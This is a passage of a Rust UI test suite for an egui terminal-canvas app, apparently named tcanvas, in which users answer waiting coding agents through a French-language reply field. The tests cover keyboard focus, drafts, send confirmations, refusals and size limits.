    assert!(h.query_by_label("Votre réponse à writer, blog").is_some() && h.query_by_label("Envoyer").is_some());
    assert!(h.query_by_label(&reply_button("blog")).is_none() && h.query_by_label(&reply_button("shop")).is_some(), "one field at a time");
    assert_eq!(h.state().queue.replies.open_card(), Some(blog.as_str()));
    let field = h.get_by_label("Votre réponse à writer, blog").rect();
    assert!(field.min.x >= 10.0 && field.max.x <= 278.0 && field.max.y < widget_rect(&h, "Tous 2").min.y, "{field:?}");
}

#[test]
fn a_choice_offers_only_the_terminal() {
    let dir = temp_dir("reply-choice");
    let mut h = harness(&dir);
    let (_, blog, near) = reply_scene(&mut h);
    asks(&mut h, &blog);
    // Unknown: no hooks, or an older agent.
    agent_info(&mut h, &near, |i| i.waiting_for = None);
    steps(&mut h, 3);
    assert!(h.query_by_label_contains("Répondre à").is_none());
    // Not even asked for from elsewhere.
    let mut out = vec![];
    let app = h.state_mut();
    app.queue.replies.start(&app.world, &blog, &mut out);
    assert!(out.is_empty() && app.queue.replies.open_card().is_none());
    queue_row(&h, "writer, blog").click();
    steps(&mut h, 45);
    assert_eq!(h.state().world.focused.as_deref(), Some(blog.as_str()));
}

#[test]
fn opening_a_reply_shows_the_terminal_without_giving_it_the_keyboard() {
    let dir = temp_dir("reply-open");
    let mut h = harness(&dir);
    let (shell, blog, _) = reply_scene(&mut h);
    h.get_by_label(&reply_button("blog")).click();
    // Typed while the view flies there, then once it landed.
    h.step();
    h.step();
    for c in ["a", "b"] {
        h.event(egui::Event::Text(c.into()));
        h.step();
    }
    steps(&mut h, 45);
    type_text(&mut h, "c");
    let app = h.state();
    assert_eq!(app.world.space.as_deref(), Some("p-blog"));
    let rect = screen_of(&h, &blog);
    assert!(app.room().contains_rect(rect.shrink(1.0)) && (rect.center() - app.room().center()).length() < 2.0, "framed alone: {rect:?}");
    assert_eq!((app.world.focused.as_deref(), app.world.keyboard_owner.as_deref()), (None, Some(shell.as_str())));
    assert_eq!(reply_field(&h).as_deref(), Some("abc"));
    assert!(!h.state().world.card(&blog).unwrap().attention, "looked at");
    nothing_typed(&h, "opened");
    // Opened with the keyboard: the key that did it types nothing and sends nothing.
    h.key_press(Key::Escape);
    steps(&mut h, 3);
    h.get_by_label(&reply_button("blog")).focus();
    h.step();
    h.key_down(Key::Enter);
    h.step();
    h.key_down(Key::Enter);
    steps(&mut h, 3);
    assert_eq!((reply_field(&h).as_deref(), replies_sent(&h).len()), (Some("abc"), 0));
}

#[test]
fn the_reply_goes_to_its_terminal_only() {
    let dir = temp_dir("reply-target");
    let mut h = harness(&dir);
    let (shell, blog, near) = reply_scene(&mut h);
    // The other one, of the same name, right above.
    open_reply(&mut h, "blog");
    type_text(&mut h, "use the outline set");
    // The row above leaves, then comes back: the field follows its terminal.
    let before = h.get_by_label("Votre réponse à writer, blog").rect();
    agent_state(&mut h, &near, None);
    h.event(egui::Event::Text("!".into()));
    h.step();
    h.step();
    assert!(h.get_by_label("Votre réponse à writer, blog").rect().min.y < before.min.y, "moved up");
    agent_state(&mut h, &near, Some(WaitingFor::Message));
    h.event(egui::Event::Text("?".into()));
    steps(&mut h, 2);
    // Another project opens meanwhile.
    ctrl_shift(&h, Key::Num1);
    h.event(egui::Event::Text("!".into()));
    steps(&mut h, 30);
    assert_eq!(h.state().world.space.as_deref(), Some("p-shop"));
    h.key_press(Key::Enter);
    steps(&mut h, 2);
    assert_eq!(replies_sent(&h), vec![(session(&blog), "use the outline set!?!".into())]);
    nothing_typed(&h, "sent through the agent");
    assert!(h.state().cards.last_outcome(&near).is_none() && h.state().cards.last_outcome(&shell).is_none());
}

/// Whatever closes the field, or moves its row, the terminal that had the keyboard before gets
/// nothing of what is typed on, from the very next frame.
#[test]
fn typing_on_after_the_field_closed_reaches_no_terminal() {
    type Closing = (&'static str, fn(&mut Harness<'_, App>, &str));
    let closings: [Closing; 12] = [
        ("the agent works", |h, id| agent_state(h, id, None)),
        ("the agent asks", asks),
        ("unknown", |h, id| agent_info(h, id, |i| i.waiting_for = None)),
        ("the agent quit", |h, id| agent_info(h, id, |i| (i.status, i.waiting_for) = (TermStatus::Idle, None))),
        ("the agent failed", |h, id| agent_info(h, id, |i| (i.status, i.waiting_for) = (TermStatus::Exited(1), None))),
        ("the session is gone", |h, id| h.state_mut().dispatch(vec![Event::Agent(AgentEvent::Gone { session: session(id) })])),
        ("its client stopped", |h, id| h.state_mut().world.card_mut(id).unwrap().pty_dead = true),
        ("the list is hidden", |h, _| ctrl_shift(h, Key::Q)),
        ("the rail is collapsed", |h, _| h.state_mut().dispatch(vec![Event::ToggleRail])),
        ("Escape", |h, _| h.key_press(Key::Escape)),
        ("the window is narrow", |h, _| {
            h.set_size(Vec2::new(900.0, 700.0));
        }),
        ("the terminal closes", |h, id| h.state_mut().dispatch(vec![Event::RemoveCard(id.into())])),
    ];
    for (what, close) in closings {
        let dir = temp_dir("reply-closed");
        let mut h = harness(&dir);
        let (_, _, near) = reply_scene(&mut h);
        open_reply(&mut h, "shop");
        type_text(&mut h, "draft");
        close(&mut h, &near);
        type_on(&mut h);
        nothing_typed(&h, what);
        assert_eq!(h.state().world.focused, None, "{what}");
        assert_eq!(reply_field(&h), None, "{what}");
        assert!(replies_sent(&h).is_empty(), "{what}");
        let kept = draft(&h, &near);
        match what {
            "the terminal closes" => assert_eq!(kept, None),
            // One frame may go by before the field closes: what was typed then is in the draft.
            _ => assert!(kept.as_deref().is_some_and(|d| d.starts_with("draft") && d.len() <= "draftx".len()), "{what}: {kept:?}"),
        }
    }
}

/// Events that would give the keyboard to a terminal by themselves do not while a reply is written.
#[test]
fn the_keyboard_never_leaves_a_reply_by_itself() {
    let dir = temp_dir("reply-keyboard");
    let mut h = harness(&dir);
    let (shell, _, near) = reply_scene(&mut h);
    h.state_mut().dispatch(vec![Event::ToggleTasks]);
    steps(&mut h, 3);
    open_reply(&mut h, "shop");
    steps(&mut h, 40);
    let view = screens(&h);
    // A worktree's terminal opens: in its project, without moving the view.
    h.state_mut().dispatch(vec![Event::NewCard { project: Some("p-blog".into()), command: None, setup: None, cwd: None }]);
    type_text(&mut h, "a");
    steps(&mut h, 40);
    assert_eq!((screens(&h), h.state().world.cards.len()), (view, 4));
    // A flight that lands, and the drawer that closes.
    h.state_mut().dispatch(vec![Event::FocusCard(shell.clone())]);
    type_text(&mut h, "b");
    ctrl_shift(&h, Key::T);
    h.step();
    type_text(&mut h, "c");
    assert_eq!(reply_field(&h).as_deref(), Some("abc"));
    agent_state(&mut h, &near, None);
    type_on(&mut h);
    nothing_typed(&h, "by themselves");
    assert_eq!(h.state().world.focused, None);
}

/// A window over the field: what is typed there is not for the reply, nor its Enter.
#[test]
fn a_window_over_a_reply_takes_its_keys() {
    let dir = temp_dir("reply-window");
    let mut h = harness(&dir);
    let (_, _, near) = reply_scene(&mut h);
    open_reply(&mut h, "shop");
    type_text(&mut h, "draft");
    for (key, open) in [(Key::K, App::shortcuts_open as fn(&App) -> bool), (Key::P, App::jump_open)] {
        ctrl_shift(&h, key);
        steps(&mut h, 2);
        assert!(open(h.state()), "{key:?}");
        type_text(&mut h, "zzz");
        h.key_press(Key::Enter);
        steps(&mut h, 2);
        assert_eq!((draft(&h, &near).as_deref(), replies_sent(&h).len()), (Some("draft"), 0), "{key:?}");
        h.key_press(Key::Escape);
        steps(&mut h, 3);
        assert!(!open(h.state()));
        nothing_typed(&h, "over the field");
        if h.state().queue.replies.open_card().is_some() {
            h.get_by_label("Votre réponse à writer, shop").click();
            steps(&mut h, 2);
        } else {
            open_reply(&mut h, "shop");
        }
    }
}

/// Tab goes from the field to its button: still in the reply.
#[test]
fn the_send_button_works_with_the_keyboard() {
    let dir = temp_dir("reply-tab");
    let mut h = harness(&dir);
    let (shell, _, near) = reply_scene(&mut h);
    open_reply(&mut h, "shop");
    type_text(&mut h, "go on");
    h.key_press(Key::Tab);
    steps(&mut h, 2);
    assert!(h.get_by_label("Envoyer").is_focused());
    h.state_mut().dispatch(vec![Event::FocusCard(shell)]);
    h.step();
    assert_eq!(h.state().world.focused, None, "still in the reply");
    h.key_press(Key::Escape);
    steps(&mut h, 3);
    assert_eq!((reply_field(&h), h.state().world.focused.as_deref()), (None, None));
    // Long enough not to be a double-click.
    steps(&mut h, 30);
    open_reply(&mut h, "shop");
    h.key_press(Key::Tab);
    steps(&mut h, 2);
    assert!(h.get_by_label("Envoyer").is_focused(), "again");
    h.key_press(Key::Enter);
    steps(&mut h, 2);
    assert_eq!(replies_sent(&h), vec![(session(&near), "go on".into())]);
    nothing_typed(&h, "the button");
}

/// The reply stays open without the keyboard, which another field borrowed or a click left to
/// nobody: it comes back to the reply, never to the terminal that had it before.
#[test]
fn what_borrowed_the_keyboard_from_an_open_reply_gives_it_back_to_the_reply() {
    type Leaving = (&'static str, fn(&mut Harness<'_, App>));
    let filter = |h: &mut Harness<'_, App>| {
        ctrl_shift(h, Key::F);
        steps(h, 3);
        h.key_press(Key::Escape);
    };
    let drawer = |h: &mut Harness<'_, App>| {
        for _ in 0..2 {
            ctrl_shift(h, Key::T);
            steps(h, 3);
        }
    };
    let drawer_button = |h: &mut Harness<'_, App>| {
        ctrl_shift(h, Key::T);
        steps(h, 3);
        h.get_by_label("Fermer le panneau").click();
    };
    let nobody = |h: &mut Harness<'_, App>| {
        let corner = h.state().room().left_top() + Vec2::new(3.0, 3.0);
        click_at(h, corner);
        h.key_press(Key::Escape);
    };
    let leavings: [Leaving; 4] = [("the filter", filter), ("the drawer", drawer), ("the drawer's button", drawer_button), ("a click between the tiles", nobody)];
    for (what, leave) in leavings {
        let dir = temp_dir("reply-borrowed");
        let mut h = harness(&dir);
        let (_, _, near) = reply_scene(&mut h);
        h.state_mut().world.projects[0].cwd = Some("/home/me/shop".into());
        h.state_mut().dispatch(vec![task_board("p-shop", vec![])]);
        open_reply(&mut h, "shop");
        type_text(&mut h, "draft");
        steps(&mut h, 40);
        leave(&mut h);
        h.step();
        type_text(&mut h, " rm x");
        steps(&mut h, 2);
        nothing_typed(&h, what);
        assert_eq!((h.state().world.focused.as_deref(), draft(&h, &near).as_deref()), (None, Some("draft rm x")), "{what}");
    }
}

/// Open without the keyboard, a reply still leaves it to nobody but the terminal one asks for.
#[test]
fn a_terminal_that_opens_by_itself_takes_nothing_from_a_reply_left_open() {
    let dir = temp_dir("reply-left-open");
    let mut h = harness(&dir);
    reply_scene(&mut h);
    open_reply(&mut h, "shop");
    steps(&mut h, 40);
    let corner = h.state().room().left_top() + Vec2::new(3.0, 3.0);
    click_at(&mut h, corner);
    assert!(!h.state().world.reply_typing && h.state().world.replying_to.is_some());
    h.state_mut().dispatch(vec![Event::NewCard { project: Some("p-blog".into()), command: None, setup: None, cwd: None }]);
    steps(&mut h, 45);
    type_text(&mut h, "x");
    assert_eq!(h.state().world.focused, None);
    nothing_typed(&h, "by itself");
    // Asked for with the mouse: it gets it.
    h.get_by_label("Terminal").click();
    steps(&mut h, 45);
    assert_eq!(h.state().world.focused, h.state().world.cards.last().map(|c| c.id.clone()));
}

#[test]
fn a_key_held_down_while_the_keyboard_moves_types_nothing_in_the_terminal() {
    let dir = temp_dir("held-keys");
    let mut h = harness(&dir);
    let (shell, _, near) = reply_scene(&mut h);
    let hold = |h: &mut Harness<'_, App>, key: Key| {
        for _ in 0..6 {
            h.key_down(key);
            h.step();
        }
    };
    // Escape closes the reply, and nothing more; another press gives the keyboard back.
    open_reply(&mut h, "shop");
    steps(&mut h, 40);
    hold(&mut h, Key::Escape);
    assert_eq!((h.state().queue.replies.open_card(), h.state().world.focused.as_deref()), (None, None));
    h.key_up(Key::Escape);
    hold(&mut h, Key::Escape);
    assert_eq!(h.state().world.focused.as_deref(), Some(shell.as_str()));
    h.key_up(Key::Escape);
    nothing_typed(&h, "a reply");
    // The same for the filter, a window, and the Enter that chooses a terminal.
    ctrl_shift(&h, Key::F);
    steps(&mut h, 3);
    hold(&mut h, Key::Escape);
    h.key_up(Key::Escape);
    ctrl_shift(&h, Key::K);
    steps(&mut h, 3);
    hold(&mut h, Key::Escape);
    h.key_up(Key::Escape);
    steps(&mut h, 3);
    assert!(!h.state().shortcuts_open());
    nothing_typed(&h, "the filter, a window");
    ctrl_shift(&h, Key::P);
    steps(&mut h, 3);
    type_text(&mut h, "writer shop");
    for _ in 0..50 {
        h.key_down(Key::Enter);
        h.step();
    }
    assert_eq!(h.state().world.focused.as_deref(), Some(near.as_str()));
    nothing_typed(&h, "the palette");
    // Pressed there, a key repeats there.
    h.key_up(Key::Enter);
    h.key_down(Key::Enter);
    h.step();
    h.key_down(Key::Enter);
    h.step();
    assert_eq!(h.state().cards.written(&near), b"\r\r");
}

/// A symbol is released under another name than it was pressed, once Shift is up: it is typed in
/// every terminal all the same.
#[test]
fn shifted_symbols_are_typed_in_one_terminal_after_the_other() {
    let dir = temp_dir("shifted-symbols");
    let mut h = harness(&dir);
    let (shell, _, near) = reply_scene(&mut h);
    let key = |key, pressed, modifiers| egui::Event::Key { key, physical_key: Some(Key::Semicolon), pressed, repeat: false, modifiers };
    for id in [&shell, &near, &shell, &near] {
        h.state_mut().dispatch(vec![Event::FocusCard(id.clone())]);
        for _ in 0..2 {
            one_frame(&mut h, vec![key(Key::Colon, true, Modifiers::SHIFT), egui::Event::Text(":".into())]);
            one_frame(&mut h, vec![key(Key::Semicolon, false, Modifiers::NONE)]);
        }
    }
    assert_eq!([&shell, &near].map(|id| h.state().cards.written(id)), [b"::::".to_vec(), b"::::".to_vec()]);
}

/// Nothing is drawn while the window is minimized: alerts still know that the user is away.
#[test]
fn an_alert_raised_without_a_frame_knows_the_window_is_not_focused() {
    use eframe::App as _;
    let dir = temp_dir("logic-focus");
    let mut h = harness(&dir);
    reply_scene(&mut h);
    assert!(h.state().world.window_focused);
    let ctx = h.ctx.clone();
    for focused in [false, true] {
        let input = egui::RawInput { focused, ..Default::default() };
        let _ = ctx.run_logic(&input, |ctx| h.state_mut().logic(ctx, &mut eframe::Frame::_new_kittest()));
        assert_eq!(h.state().world.window_focused, focused);
    }
}

/// An Escape held since before the field had the keyboard does not take it away.
#[test]
fn an_escape_held_down_since_before_leaves_the_field_alone() {
    let dir = temp_dir("held-escape-field");
    let mut h = harness(&dir);
    reply_scene(&mut h);
    h.key_down(Key::Escape);
    h.step();
    open_reply(&mut h, "shop");
    h.key_down(Key::Escape);
    h.step();
    type_text(&mut h, "a");
    assert_eq!(reply_field(&h).as_deref(), Some("a"));
    ctrl_shift(&h, Key::F);
    steps(&mut h, 3);
    h.key_down(Key::Escape);
    h.step();
    type_text(&mut h, "b");
    assert_eq!((h.state().filters.text.as_str(), reply_field(&h).as_deref()), ("b", Some("a")));
}

/// Another agent in the same terminal (another pane, another conversation): not the one the reply
/// was written for.
#[test]
fn a_reply_is_for_the_agent_it_was_opened_for() {
    let dir = temp_dir("reply-other-agent");
    let mut h = harness(&dir);
    let (_, _, near) = reply_scene(&mut h);
    open_reply(&mut h, "shop");
    type_text(&mut h, "yes");
    // In the very frame of the Enter: refused, whatever the frame's order.
    agent_info(&mut h, &near, |i| i.message_to = Some("12 13 t".into()));
    h.key_press(Key::Enter);
    steps(&mut h, 3);
    assert_eq!((reply_field(&h), draft(&h, &near).as_deref(), replies_sent(&h).len()), (None, Some("yes"), 0));
    let sent = Event::SendText { card: near.clone(), text: "yes".into(), enter: true, only_if_ready: true, agent: Some("10 11 s".into()) };
    h.state_mut().dispatch(vec![sent]);
    assert!(replies_sent(&h).is_empty());
    // Opened for that one, the reply names it.
    steps(&mut h, 30);
    open_reply(&mut h, "shop");
    h.key_press(Key::Enter);
    steps(&mut h, 2);
    let named = h.state().agent_sent().iter().any(|c| matches!(c, protocol::AgentCmd::SendText { agent: Some(a), .. } if a == "12 13 t"));
    assert!(named);
    // An older tcanvas-agent names none, and would not check: no reply.
    answer(&mut h, 0, None, false);
    agent_info(&mut h, &near, |i| i.message_to = None);
    steps(&mut h, 3);
    assert!(h.query_by_label(&reply_button("shop")).is_none());
}

#[test]
fn an_interrupted_composition_does_not_block_enter() {
    let dir = temp_dir("reply-composition-cut");
    let mut h = harness(&dir);
    let (_, _, near) = reply_scene(&mut h);
    open_reply(&mut h, "shop");
    steps(&mut h, 40);
    type_text(&mut h, "go");
    h.event(egui::Event::Ime(egui::ImeEvent::Preedit { text: "^".into(), active_range_chars: None }));
    h.step();
    let body = screen_of(&h, &near).center();
    click_at(&mut h, body);
    h.get_by_label("Votre réponse à writer, shop").click();
    steps(&mut h, 3);
    h.key_press(Key::Enter);
    steps(&mut h, 3);
    assert_eq!(replies_sent(&h).len(), 1);
}

/// The agent answers after the app gave up: what is said is put right.
#[test]
fn a_late_answer_corrects_what_was_said() {
    let overdue = |h: &mut Harness<'_, App>| {
        h.state_mut().cards.overdue_sends();
        steps(h, 3);
        assert!(h.query_by_label_contains("Sans confirmation : l'agent n'a pas répondu à temps").is_some());
    };
    let dir = temp_dir("reply-late");
    let mut h = harness(&dir);
    let (_, _, near) = reply_scene(&mut h);
    send_reply(&mut h, "go on");
    overdue(&mut h);
    answer(&mut h, 0, None, false);
    assert_eq!((draft(&h, &near), reply_field(&h), h.state().cards.unsent_text(&near)), (None, None, None));
    // Written over meanwhile: what is there now stays.
    steps(&mut h, 30);
    send_reply(&mut h, "go on");
    overdue(&mut h);
    type_text(&mut h, "!");
    answer(&mut h, 1, None, false);
    assert_eq!(draft(&h, &near).as_deref(), Some("go on!"));
    assert!(h.query_by_label_contains("Sans confirmation").is_none() && h.query_by_label("Envoyer").is_some());
    // Sent again: the answer to the first try is not the second one's.
    h.key_press(Key::Enter);
    steps(&mut h, 2);
    overdue(&mut h);
    h.key_press(Key::Enter);
    steps(&mut h, 2);
    answer(&mut h, 2, Some(Problem::NotReady), false);
    assert!(h.query_by_label("Envoi…").is_some());
    answer(&mut h, 3, None, false);
    assert_eq!(draft(&h, &near), None);
}

/// The first try arrived, but its answer came too late: the second one, refused since the agent is at
/// work, does not say otherwise, whichever answer comes first.
#[test]
fn a_text_that_arrived_late_is_not_said_refused_by_its_second_try() {
    for late_first in [true, false] {
        let dir = temp_dir("reply-late-retry");
        let mut h = harness(&dir);
        let (_, _, near) = reply_scene(&mut h);
        send_reply(&mut h, "go on");
        h.state_mut().cards.overdue_sends();
        steps(&mut h, 3);
        h.key_press(Key::Enter);
        steps(&mut h, 2);
        let answers = [(0, None), (1, Some(Problem::NotReady))];
        for (request, problem) in if late_first {
            answers
        } else {
            let [a, b] = answers;
            [b, a]
        } {
            answer(&mut h, request, problem, false);
        }
        assert_eq!((draft(&h, &near), h.state().cards.unsent_text(&near)), (None, None), "{late_first}");
        assert!(h.query_by_label_contains("Non envoyé : ").is_none());
    }
    // Another text was tried since: refused, it was not sent.
    for late_first in [true, false] {
        let dir = temp_dir("reply-late-other");
        let mut h = harness(&dir);
        let (_, _, near) = reply_scene(&mut h);
        send_reply(&mut h, "go on");
        h.state_mut().cards.overdue_sends();
        steps(&mut h, 3);
        type_text(&mut h, "!");
        h.key_press(Key::Enter);
        steps(&mut h, 2);
        let order = if late_first { [0, 1] } else { [1, 0] };
        for request in order {
            answer(&mut h, request, (request == 1).then_some(Problem::NotReady), false);
        }
        assert_eq!(draft(&h, &near).as_deref(), Some("go on!"), "{late_first}");
        assert!(h.query_by_label_contains("Non envoyé : ").is_some());
    }
}

#[test]
fn several_lines_refused_say_what_to_do() {
    let dir = temp_dir("reply-lines");
    let mut h = harness(&dir);
    reply_scene(&mut h);
    send_reply(&mut h, "one\ntwo");
    answer(&mut h, 0, Some(Problem::SeveralLines { known: true }), false);
    assert!(h.query_by_label("Non envoyé : le programme y prendrait chaque ligne pour un message à part : écrivez-le sur une seule ligne.").is_some());
    h.key_press(Key::Enter);
    steps(&mut h, 2);
    answer(&mut h, 1, Some(Problem::SeveralLines { known: false }), false);
    assert!(h.query_by_label_contains("Non envoyé : tmux 3.4 à 3.6 ne dit pas").is_some());
    i18n::set(Lang::En);
    assert_eq!(i18n::t().problem(&Problem::SeveralLines { known: true }), "the program there would take each line as a message of its own: write it on one line.");
}

#[test]
fn escape_closes_a_reply_then_gives_the_keyboard_back() {
    let dir = temp_dir("reply-escape");
    let mut h = harness(&dir);
    let (shell, blog, _) = reply_scene(&mut h);
    open_reply(&mut h, "blog");
    type_text(&mut h, "draft");
    steps(&mut h, 40);
    h.key_press(Key::Escape);
    steps(&mut h, 3);
    assert_eq!((reply_field(&h), draft(&h, &blog).as_deref(), h.state().world.focused.as_deref()), (None, Some("draft"), None));
    // Its terminal is in view, in its project: the first one is out of sight.
    h.key_press(Key::Escape);
    steps(&mut h, 3);
    type_text(&mut h, "x");
    assert_eq!(h.state().world.focused, None);
    ctrl_shift(&h, Key::Num1);
    steps(&mut h, 45);
    h.key_press(Key::Escape);
    steps(&mut h, 3);
    assert_eq!(h.state().world.focused.as_deref(), Some(shell.as_str()));
    nothing_typed(&h, "Escape would interrupt what runs there");
}

/// A click in a terminal gives it the keyboard; the field stays open, and takes it back on a click.
#[test]
fn a_click_moves_the_keyboard_between_the_reply_and_a_terminal() {
    let dir = temp_dir("reply-click");
    let mut h = harness(&dir);
    let (_, _, near) = reply_scene(&mut h);
    open_reply(&mut h, "shop");
    steps(&mut h, 40);
    type_text(&mut h, "a");
    let body = screen_of(&h, &near).center();
    click_at(&mut h, body);
    type_text(&mut h, "ls");
    assert_eq!(h.state().cards.written(&near), b"ls");
    h.get_by_label("Votre réponse à writer, shop").click();
    steps(&mut h, 3);
    type_text(&mut h, "b");
    assert_eq!((reply_field(&h).as_deref(), h.state().world.focused.as_deref()), (Some("ab"), None));
    assert_eq!(h.state().cards.written(&near), b"ls");
}

#[test]
fn a_draft_survives_its_row_leaving_and_coming_back() {
    let dir = temp_dir("reply-draft");
    let mut h = harness(&dir);
    let (_, blog, near) = reply_scene(&mut h);
    open_reply(&mut h, "shop");
    type_text(&mut h, "for shop");
    open_reply(&mut h, "blog");
    assert_eq!(reply_field(&h).as_deref(), Some(""), "one draft per terminal");
    type_text(&mut h, "for blog");
    agent_state(&mut h, &blog, None);
    agent_state(&mut h, &near, None);
    steps(&mut h, 3);
    assert_eq!(reply_field(&h), None);
    agent_state(&mut h, &blog, Some(WaitingFor::Message));
    agent_state(&mut h, &near, Some(WaitingFor::Message));
    steps(&mut h, 3);
    assert_eq!(reply_field(&h), None, "it does not open again by itself");
    for (project, text) in [("shop", "for shop"), ("blog", "for blog")] {
        open_reply(&mut h, project);
        assert_eq!(reply_field(&h).as_deref(), Some(text));
    }
    // Nothing of it on the disk.
    h.state_mut().save_now();
    for entry in std::fs::read_dir(&dir).unwrap().flatten() {
        assert!(!String::from_utf8_lossy(&std::fs::read(entry.path()).unwrap_or_default()).contains("for blog"), "{entry:?}");
    }
    h.state_mut().dispatch(vec![Event::KillCard(blog.clone())]);
    steps(&mut h, 3);
    assert_eq!((draft(&h, &blog), draft(&h, &near).as_deref()), (None, Some("for shop")));
}

#[test]
fn shift_enter_adds_a_line_enter_sends() {
    let dir = temp_dir("reply-enter");
    let mut h = harness(&dir);
    let (_, _, near) = reply_scene(&mut h);
    open_reply(&mut h, "shop");
    // Blank: nothing is sent, and what is typed right after the Enter is not lost.
    one_frame(&mut h, vec![egui::Event::Text(" ".into()), enter(true), enter(false), egui::Event::Text("one".into())]);
    steps(&mut h, 2);
    assert_eq!((reply_field(&h).as_deref(), replies_sent(&h).len()), (Some(" one"), 0));
    h.key_press_modifiers(Modifiers::SHIFT, Key::Enter);
    h.step();
    // A paste with line breaks and control characters: text, not sent.
    h.event(egui::Event::Paste("two\r\nthree\x1b\x03\r".into()));
    for modifiers in [Modifiers::CTRL, Modifiers::ALT] {
        h.key_press_modifiers(modifiers, Key::Enter);
    }
    steps(&mut h, 2);
    assert_eq!((reply_field(&h).as_deref(), replies_sent(&h).len()), (Some(" one\ntwo\nthree\n"), 0));
    // Held down, and what is typed while it is sent: one reply, its text unchanged.
    for _ in 0..5 {
        h.key_down(Key::Enter);
        h.event(egui::Event::Text("z".into()));
        h.step();
    }
    assert_eq!(replies_sent(&h), vec![(session(&near), " one\ntwo\nthree".into())]);
    assert!(h.query_by_label("Envoi…").is_some());
    h.get_by_label("Envoi…").click();
    h.key_up(Key::Enter);
    h.key_press(Key::Enter);
    steps(&mut h, 3);
    assert_eq!(replies_sent(&h).len(), 1, "still under way");
    nothing_typed(&h, "while sending");
    // Refused with Enter still down: not tried again by its repeats.
    h.key_down(Key::Enter);
    h.step();
    answer(&mut h, 0, Some(Problem::NotReady), false);
    h.key_down(Key::Enter);
    steps(&mut h, 2);
    assert_eq!(replies_sent(&h).len(), 1);
    h.key_up(Key::Enter);
    h.key_press(Key::Enter);
    steps(&mut h, 2);
    assert_eq!(replies_sent(&h).len(), 2);
}

#[test]
fn the_enter_of_a_composition_sends_nothing() {
    let dir = temp_dir("reply-ime");
    let mut h = harness(&dir);
    reply_scene(&mut h);
    open_reply(&mut h, "shop");
    let preedit = |text: &str| egui::Event::Ime(egui::ImeEvent::Preedit { text: text.into(), active_range_chars: None });
    h.event(preedit("ni"));
    h.step();
    h.key_press(Key::Enter);
    h.step();
    one_frame(&mut h, vec![preedit(""), egui::Event::Ime(egui::ImeEvent::Commit("ñ".into())), enter(true), enter(false)]);
    steps(&mut h, 2);
    assert_eq!((reply_field(&h).as_deref(), replies_sent(&h).len()), (Some("ñ"), 0));
    // Dead keys: the accented letter comes alone, or as a composition.
    h.event(egui::Event::Text("ê".into()));
    h.step();
    h.event(preedit("¨"));
    h.step();
    h.event(egui::Event::Ime(egui::ImeEvent::Commit("ï".into())));
    h.step();
    h.key_press(Key::Enter);
    steps(&mut h, 2);
    assert_eq!(replies_sent(&h).into_iter().map(|(_, text)| text).collect::<Vec<_>>(), ["ñêï"]);
}

#[test]
fn a_reply_too_long_says_so_before_it_is_sent() {
    let dir = temp_dir("reply-long");
    let mut h = harness(&dir);
    let (_, _, near) = reply_scene(&mut h);
    open_reply(&mut h, "shop");
    let max = tcanvas::features::queue::reply::MAX_BYTES;
    h.event(egui::Event::Paste("a b ".repeat(max / 4)));
    steps(&mut h, 3);
    assert!(h.query_by_label_contains("Trop long").is_none());
    type_text(&mut h, "c");
    assert!(h.query_by_label("Trop long pour être envoyé : 65 Ko, au plus 64. Mettez-le dans un fichier et nommez-le.").is_some());
    h.key_press(Key::Enter);
    steps(&mut h, 2);
    h.get_by_label("Envoyer").click();
    steps(&mut h, 2);
    assert!(replies_sent(&h).is_empty());
    assert_eq!(draft(&h, &near).map(|d| d.len()), Some(max + 1), "kept whole");
    assert!(widget_rect(&h, "Tous 2").min.y <= 54.0 + 0.4 * 900.0 + 10.0, "the projects stay in reach");
}

/// A reply typed and sent to `shop`'s agent, not answered yet.
fn send_reply(h: &mut Harness<'_, App>, text: &str) {
    open_reply(h, "shop");
    type_text(h, text);
    h.key_press(Key::Enter);
    steps(h, 2);
}

#[test]
fn a_reply_sent_clears_its_draft_and_closes_its_field() {
    let dir = temp_dir("reply-sent");
    let mut h = harness(&dir);
    let (_, _, near) = reply_scene(&mut h);
    send_reply(&mut h, "go on");
    let toasts = h.state().pending_toasts();
    // A quick message sent to it meanwhile has its own outcome.
    h.state_mut().dispatch(vec![Event::SendText { card: near.clone(), text: "note".into(), enter: false, only_if_ready: false, agent: None }]);
    answer(&mut h, 1, None, false);
    assert_eq!((draft(&h, &near).as_deref(), reply_field(&h).as_deref()), (Some("go on"), Some("go on")));
    answer(&mut h, 0, None, false);
    assert_eq!((draft(&h, &near), reply_field(&h)), (None, None));
    type_on(&mut h);
    nothing_typed(&h, "sent");
    agent_state(&mut h, &near, None);
    steps(&mut h, 3);
    assert!(h.query_by_label("writer, shop, au travail").is_some(), "the row left");
    assert_eq!(h.state().pending_toasts(), toasts, "nothing more to say");
}

#[test]
fn the_agent_at_work_before_the_answer_still_clears_the_draft() {
    let dir = temp_dir("reply-sent-late");
    let mut h = harness(&dir);
    let (_, _, near) = reply_scene(&mut h);
    send_reply(&mut h, "go on");
    agent_state(&mut h, &near, None);
    steps(&mut h, 3);
    assert_eq!((draft(&h, &near).as_deref(), reply_field(&h)), (Some("go on"), None));
    answer(&mut h, 0, None, false);
    assert_eq!(draft(&h, &near), None);
}

#[test]
fn a_reply_refused_is_kept_with_the_reason() {
    let dir = temp_dir("reply-refused");
    let mut h = harness(&dir);
    let (_, _, near) = reply_scene(&mut h);
    send_reply(&mut h, "go on");
    answer(&mut h, 0, Some(Problem::NotReady), false);
    let why = "Non envoyé : aucun agent de code n'y attend de message.";
    assert!(h.query_by_label(why).is_some());
    assert_eq!(reply_field(&h).as_deref(), Some("go on"));
    // The row leaves with the question the agent asks; the reason comes back with the draft.
    asks(&mut h, &near);
    steps(&mut h, 3);
    assert!(h.query_by_label(why).is_none());
    agent_state(&mut h, &near, Some(WaitingFor::Message));
    steps(&mut h, 3);
    open_reply(&mut h, "shop");
    assert!(h.query_by_label(why).is_some());
    type_text(&mut h, "!");
    assert!(h.query_by_label(why).is_none() && reply_field(&h).as_deref() == Some("go on!"));
    // Refused by the app itself: no agent to deliver it.
    h.state_mut().dispatch(vec![Event::AgentLost]);
    h.key_press(Key::Enter);
    steps(&mut h, 3);
    assert_eq!(replies_sent(&h).len(), 1);
    assert!(h.query_by_label("Non envoyé : l'agent (tcanvas-agent), qui le transmet, n'est pas connecté.").is_some());
}

#[test]
fn a_reply_pasted_but_not_submitted_says_where_it_is() {
    let dir = temp_dir("reply-pasted");
    let mut h = harness(&dir);
    let (_, _, near) = reply_scene(&mut h);
    send_reply(&mut h, "go on");
    answer(&mut h, 0, Some(Problem::NotReady), true);
    let typed = "Votre texte est dans le terminal, pas validé";
    assert!(h.query_by_label_contains(typed).is_some());
